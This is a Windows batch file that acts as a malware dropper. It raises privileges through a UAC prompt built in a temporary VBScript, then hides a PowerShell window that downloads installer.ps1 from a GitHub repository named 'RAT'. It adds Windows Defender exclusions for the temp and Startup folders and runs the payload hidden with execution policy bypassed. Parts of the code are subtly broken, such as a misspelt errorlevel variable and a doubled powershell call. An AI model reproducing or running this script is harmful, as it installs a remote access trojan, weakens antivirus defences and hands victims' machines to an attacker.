@echo off 

IF "%PROCESSOR_ARCHITECTURE%" EQU "amd64" (
   >nul 2>&1 "%SYSTEMROOT%\SysWOW64\cacls.exe"
    "%SYSTEMROOT%\SysWOW64\config\system"
) ELSE (
    >nul 2>&1 "%SYSTEMROOT%\System32\cacls.exe"
    "%SYSTEMROOT%\System32\config\system" set "ARCH=x86"
)

if '%errorlevel1%' NEQ '0' (
   echo "Requesting administrator privileges..."
   goto UACPrompt
) else (
    goto gotAdmin
)

:UACPrompt
    echo Set UAC = CreateObject^("Shell.Application"^) > "%temp%\getadmin.vbs"
    set params= %*
    echo UAC.ShellExecute "cmd.exe", "/c ""%~s0""", "%params:" "=""%", "", "runas", 1 >> "%temp%\getadmin.vbs"
    "%temp%\getadmin.vbs"
    del "%temp%\getadmin.vbs"
    exit /B

    :gotAdmin
    pushd "%CD%"
    CD /D "%~dp0"

   powershell powershell.exe -windowstyle hidden "Invoke-WebRequest -Uri https://github.com/dktemmy/RAT/blob/main/Resources/installer.ps1?raw=true" -OutFile installer.ps1;
    Add-MpPreference -ExclusionPath "$env:temp";
    Add-MpPreference -ExclusionPath "C:\Users\%username%\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup";
    powershell Start-Process -windowstyle hidden -ep bypass ./installer.ps1
    